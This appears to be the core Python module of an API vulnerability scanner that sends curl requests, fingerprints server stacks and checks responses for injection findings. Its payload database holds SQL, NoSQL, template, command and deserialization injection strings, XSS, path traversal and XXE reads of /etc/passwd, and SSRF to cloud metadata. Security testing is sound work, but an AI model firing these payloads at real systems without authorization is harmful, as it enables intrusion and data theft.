#!/usr/bin/env python3
"""
engine.py – Enterprise API vulnerability scanner core.
Expanded payloads, environment fingerprinting, and confidence scoring.
"""
import subprocess
import json
import re
import time
import logging
import urllib.parse
from typing import List, Dict, Any, Optional, Tuple, Set
from dataclasses import dataclass

logger = logging.getLogger("apisentry.engine")


# ----------------------------------------------------------------------
# cURL executor
# ----------------------------------------------------------------------
class CurlExecutor:
    @staticmethod
    def run(
        method: str,
        url: str,
        headers: Dict[str, str] = None,
        data: str = None,
        params: Dict[str, str] = None,
        cookies: Dict[str, str] = None,
        timeout: int = 15,
        follow_redirects: bool = False,
        raw_curl_args: List[str] = None,
    ) -> Dict[str, Any]:
        cmd = ["curl", "-s", "-i", "-X", method]
        if headers:
            for k, v in headers.items():
                cmd.extend(["-H", f"{k}: {v}"])
        if data:
            cmd.extend(["-d", data])
        if cookies:
            cookie_str = "; ".join(f"{k}={v}" for k, v in cookies.items())
            cmd.extend(["-H", f"Cookie: {cookie_str}"])
        if follow_redirects:
            cmd.append("-L")
        if timeout:
            cmd.extend(["--max-time", str(timeout)])
        if raw_curl_args:
            cmd.extend(raw_curl_args)

        # Build URL with query parameters
        if params:
            parsed = urllib.parse.urlparse(url)
            query = urllib.parse.parse_qs(parsed.query)
            query.update(params)
            new_query = urllib.parse.urlencode(query, doseq=True)
            url = urllib.parse.urlunparse(parsed._replace(query=new_query))
        cmd.append(url)

        try:
            start = time.time()
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 2)
            elapsed = time.time() - start
        except subprocess.TimeoutExpired:
            return {"status": 0, "headers": {}, "body": "", "time_total": timeout + 2, "error": "timeout"}
        except Exception as e:
            return {"status": 0, "headers": {}, "body": "", "time_total": 0, "error": str(e)}

        raw = proc.stdout
        header_end = raw.find("\r\n\r\n")
        if header_end == -1:
            return {"status": 0, "headers": {}, "body": raw, "time_total": elapsed}

        header_part = raw[:header_end]
        body = raw[header_end + 4:]
        lines = header_part.split("\r\n")
        status_line = lines[0] if lines else ""
        status_code = 0
        status_match = re.match(r"HTTP/\d\.\d\s+(\d{3})", status_line)
        if status_match:
            status_code = int(status_match.group(1))

        headers_dict = {}
        for line in lines[1:]:
            if ": " in line:
                key, val = line.split(": ", 1)
                headers_dict[key.strip().lower()] = val.strip()

        return {
            "status": status_code,
            "headers": headers_dict,
            "body": body,
            "time_total": elapsed,
        }


# ----------------------------------------------------------------------
# Expanded Payload Database
# ----------------------------------------------------------------------
class PayloadDB:
    SQLI_ERROR = [
        "'", '"', "' OR '1'='1", '" OR "1"="1', "' OR 1=1--", "1' AND 1=2--",
        "1' UNION SELECT NULL--", "1' AND 1=CONVERT(int,@@version)--",
        "1' AND 1=1--", "'; EXEC xp_cmdshell('ping 127.0.0.1')--",
    ]
    SQLI_TIME = [
        ("sleep(5)-- -", "time"), ("pg_sleep(5)--", "time"),
        ("WAITFOR DELAY '0:0:5'--", "time"), ("benchmark(10000000,MD5(1))", "time"),
    ]
    NOSQLI = [
        '{"$gt": ""}', '{"$ne": null}', '{"$regex": ".*"}',
        "';return true;var foo='", '" || 1==1//',
        '{"$where": "1"}', '{"$gt": {"$regex": ".*"}}',
    ]
    XSS = [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
        "\"><svg onload=alert(1)>", "';alert(1)//",
        "<body onload=alert(1)>", "<details open ontoggle=alert(1)>",
    ]
    SSTI = [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "${{7*7}}", "{{= 7*7}}",
    ]
    PATH_TRAVERSAL = [
        "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
        "....//....//etc/passwd", "/etc/passwd",
    ]
    XXE = [
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
    ]
    SSRF = [
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost:8080/admin",
        "http://[::1]:80/",
    ]
    OPEN_REDIRECT = ["//evil.com", "https://evil.com", "\\\\evil.com"]
    CMD_INJ = ["; ls", "| ls", "`ls`", "$(ls)", "& ping -c 5 127.0.0.1 &"]

    PHP = {
        "sqli_error": ["' OR '1'='1"],
        "xss": ["<?php echo '<script>alert(1)</script>'; ?>"],
        "cmd_injection": ["; system('id');"],
        "deserialization": ['O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}'],
    }
    JAVA = {
        "sqli_error": ["' OR '1'='1"],
        "ssti": ["${7*7}", "#{7*7}", "${applicationScope}"],
        "deserialization": ['rO0AB... (ysoserial payload stub)'],
    }
    PYTHON = {
        "sqli_error": ["' OR '1'='1"],
        "ssti": ["{{7*7}}", "{{config}}", "{{''.__class__.__mro__[1].__subclasses__()}}"],
        "cmd_injection": ["__import__('os').system('id')"],
    }
    NODE = {
        "sqli_error": ["' OR 1=1--"],
        "ssti": ["{{7*7}}", "{{constructor.constructor('return this.process')().mainModule.require('child_process').execSync('id').toString()}}"],
        "deserialization": ['{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\', function(){});}()"}'],
    }
    RUBY = {
        "sqli_error": ["' OR '1'='1"],
        "ssti": ["<%= 7*7 %>", "<%= system('id') %>"],
        "cmd_injection": ["`id`"],
    }

    @staticmethod
    def get_generic(category: str) -> List[Tuple[str, str]]:
        mapping = {
            "sqli_error": [(p, "error") for p in PayloadDB.SQLI_ERROR],
            "sqli_time": PayloadDB.SQLI_TIME,
            "nosqli": [(p, "content") for p in PayloadDB.NOSQLI],
            "xss": [(p, "content") for p in PayloadDB.XSS],
            "ssti": [(p, "content") for p in PayloadDB.SSTI],
            "path_traversal": [(p, "content") for p in PayloadDB.PATH_TRAVERSAL],
            "xxe": [(p, "content") for p in PayloadDB.XXE],
            "ssrf": [(p, "content") for p in PayloadDB.SSRF],
            "open_redirect": [(p, "redirect") for p in PayloadDB.OPEN_REDIRECT],
            "cmd_injection": [(p, "content") for p in PayloadDB.CMD_INJ],
        }
        return mapping.get(category, [])

    @staticmethod
    def get_environment_payloads(env: str, category: str) -> List[Tuple[str, str]]:
        env_map = {
            "php": PayloadDB.PHP,
            "java": PayloadDB.JAVA,
            "python": PayloadDB.PYTHON,
            "node": PayloadDB.NODE,
            "ruby": PayloadDB.RUBY,
        }
        env_payloads = env_map.get(env, {})
        payloads = env_payloads.get(category, [])
        if category in ["sqli_error"]:
            return [(p, "error") for p in payloads]
        if category in ["cmd_injection", "ssti", "deserialization"]:
            return [(p, "content") for p in payloads]
        return [(p, "content") for p in payloads]


# ----------------------------------------------------------------------
# Environment Fingerprinter
# ----------------------------------------------------------------------
class EnvironmentFingerprinter:
    TECH_SIGNATURES = {
        "php": [r"X-Powered-By: PHP", r"\.php", r"PHPSESSID", r"Set-Cookie: PHPSESSID"],
        "java": [r"JSESSIONID", r"\.jsp", r"Server: Apache-Coyote", r"X-Powered-By: Servlet"],
        "python": [r"__utm", r"X-Powered-By: Werkzeug", r"\.py", r"python"],
        "node": [r"X-Powered-By: Express", r"\.js", r"node", r"X-Powered-By: Node"],
        "ruby": [r"X-Powered-By: Phusion", r"\.rb", r"_session_id=.*rails"],
        "aspnet": [r"X-AspNet-Version", r"__VIEWSTATE", r"\.aspx"],
    }

    @classmethod
    def fingerprint(cls, headers: Dict[str, str], body: str, url: str) -> str:
        clues = {tech: 0 for tech in cls.TECH_SIGNATURES}
        headers_str = "\n".join(f"{k}: {v}" for k, v in headers.items())
        combined = f"{headers_str}\n{body}\n{url}"

        for tech, patterns in cls.TECH_SIGNATURES.items():
            for pat in patterns:
                if re.search(pat, combined, re.IGNORECASE):
                    clues[tech] += 1

        if max(clues.values(), default=0) > 0:
            best = max(clues, key=clues.get)
            if clues[best] >= 1:
                return best
        return "generic"


# ----------------------------------------------------------------------
# Vulnerability Scanner
# ----------------------------------------------------------------------
@dataclass
class Finding:
    category: str
    payload: str
    confidence: str  # high, medium, low
    evidence: str
    param_injected: Optional[str] = None
    request_info: Dict[str, Any] = None
    response_snippet: str = ""


class VulnerabilityScanner:
    def __init__(
        self,
        target_url: str,
        method: str = "GET",
        headers: Dict[str, str] = None,
        body_data: str = None,
        params: Dict[str, str] = None,
        cookies: Dict[str, str] = None,
        timeout: int = 15,
        browser_confirm: bool = False,
    ):
        self.target_url = target_url
        self.method = method.upper()
        self.headers = headers or {}
        self.body_data = body_data
        self.params = params or {}
        self.cookies = cookies or {}
        self.timeout = timeout
        self.browser_confirm = browser_confirm
        self.findings: List[Finding] = []

    # ------------------------------------------------------------------
    # NEW METHOD: build a URL with payload injected into a GET param
    # ------------------------------------------------------------------
    def build_live_url(self, payload: str, param: Optional[str] = None) -> str:
        """Construct a GET URL with the given payload injected into the specified parameter.
        If param is None, use the first parameter from self.params (if any).
        If no parameters exist, returns the base target URL unchanged.
        """
        from urllib.parse import urlencode, urlparse, urlunparse

        new_params = self.params.copy()
        if param and param in new_params:
            new_params[param] = payload
        elif not param and new_params:
            first = next(iter(new_params))
            new_params[first] = payload
            param = first
        # else no parameters – return base URL

        query = urlencode(new_params, doseq=True)
        parsed = urlparse(self.target_url)
        return urlunparse(parsed._replace(query=query))

    # ------------------------------------------------------------------
    # The rest of the scanner methods (unchanged from earlier)
    # ------------------------------------------------------------------
    def _inject_params(self, payload: str, param_to_inject: Optional[str] = None) -> Tuple[Dict, str]:
        new_params = self.params.copy()
        new_body = self.body_data
        if param_to_inject and param_to_inject in new_params:
            new_params[param_to_inject] = payload
        elif param_to_inject is None and new_params:
            first = next(iter(new_params))
            new_params[first] = payload
            param_to_inject = first
        elif new_body:
            if "INJECT" in new_body:
                new_body = new_body.replace("INJECT", payload)
            else:
                try:
                    import json
                    data = json.loads(new_body)
                    for k, v in data.items():
                        if isinstance(v, str):
                            data[k] = payload
                            new_body = json.dumps(data)
                            param_to_inject = k
                            break
                except:
                    pass
        return new_params, new_body

    def _send_request(self, payload: str, param: Optional[str] = None) -> Dict[str, Any]:
        new_params, new_body = self._inject_params(payload, param)
        return CurlExecutor.run(
            method=self.method,
            url=self.target_url,
            headers=self.headers,
            data=new_body,
            params=new_params,
            cookies=self.cookies,
            timeout=self.timeout,
        )

    def _detect(self, category: str, payload: str, det_type: str,
                resp: Dict[str, Any], param: str) -> Optional[Finding]:
        body = resp["body"]
        elapsed = resp["time_total"]
        headers = resp.get("headers", {})

        if det_type == "time":
            if elapsed > 4.5:
                confirm_payload = payload.replace("sleep(5)", "sleep(1)").replace("WAITFOR DELAY '0:0:5'", "WAITFOR DELAY '0:0:1'")
                if confirm_payload != payload:
                    conf_resp = self._send_request(confirm_payload, param)
                    if conf_resp["time_total"] < 2.5 and elapsed > 4.5:
                        return Finding(category, payload, "high",
                                       f"Time‑based: {elapsed:.2f}s vs {conf_resp['time_total']:.2f}s",
                                       param, {}, body[:200])
                if elapsed > 5.5:
                    return Finding(category, payload, "high", f"Time delay {elapsed:.2f}s", param, {}, body[:200])

        elif det_type == "error":
            sql_errors = [r"SQL syntax.*MySQL", r"Warning.*mssql_", r"ORA-[0-9]{5}",
                          r"PostgreSQL.*ERROR", r"SQLite3::", r"Unclosed quotation mark"]
            for pat in sql_errors:
                if re.search(pat, body, re.IGNORECASE):
                    return Finding(category, payload, "high",
                                   f"SQL error: {re.search(pat, body).group()}", param, {}, body[:200])

        elif det_type == "content":
            if payload in body:
                if category == "xss":
                    return Finding(category, payload, "medium", "Payload reflected in response", param, {}, body[:200])
                elif category == "ssti" and "49" in body:
                    return Finding(category, payload, "high", "SSTI eval: 7*7=49", param, {}, body[:200])
                elif category == "path_traversal" and ("root:" in body or "[extensions]" in body):
                    return Finding(category, payload, "high", "File content leaked", param, {}, body[:200])
                elif category == "xxe" and "root:" in body:
                    return Finding(category, payload, "high", "XXE read successful", param, {}, body[:200])
                elif category == "ssrf" and ("ami-id" in body or "instance-id" in body):
                    return Finding(category, payload, "high", "Cloud metadata accessed", param, {}, body[:200])
                elif category == "cmd_injection" and ("uid=" in body or "gid=" in body):
                    return Finding(category, payload, "high", "Command output reflected", param, {}, body[:200])

        elif det_type == "redirect":
            location = headers.get("location", "")
            if payload in location:
                return Finding(category, payload, "medium", f"Redirect to: {location}", param, {}, "")

        return None

    def scan_with_payloads(self, payload_list: List[Tuple[str, str, str, Optional[str]]]) -> List[Finding]:
        findings = []
        for cat, payload, det_type, param_target in payload_list:
            resp = self._send_request(payload, param_target)
            finding = self._detect(cat, payload, det_type, resp, param_target)
            if finding:
                findings.append(finding)
        return findings

    def get_all_injectable_params(self) -> List[str]:
        param_list = list(self.params.keys())
        if self.body_data:
            try:
                data = json.loads(self.body_data)
                param_list.extend(k for k, v in data.items() if isinstance(v, str))
            except:
                pass
        return param_list

    def run_scan(self) -> List[Finding]:
        logger.info(f"Starting scan on {self.target_url}")
        baseline = self._send_request("")
        if baseline.get("error"):
            logger.error(f"Baseline request failed: {baseline['error']}")
            return []

        param_names = list(self.params.keys()) if self.params else ["body_param"]
        param_values = list(self.params.values()) if self.params else [self.body_data or ""]
        # Quick context analysis (simplified)
        categories = ["sqli_error", "sqli_time", "xss", "ssti", "open_redirect"]
        findings = []
        for cat in categories:
            for payload, det_type in PayloadDB.get_generic(cat):
                resp = self._send_request(payload)
                finding = self._detect(cat, payload, det_type, resp, next(iter(self.params) if self.params else None))
                if finding:
                    findings.append(finding)
        self.findings = [f for f in findings if f.confidence == "high"]
        return self.findings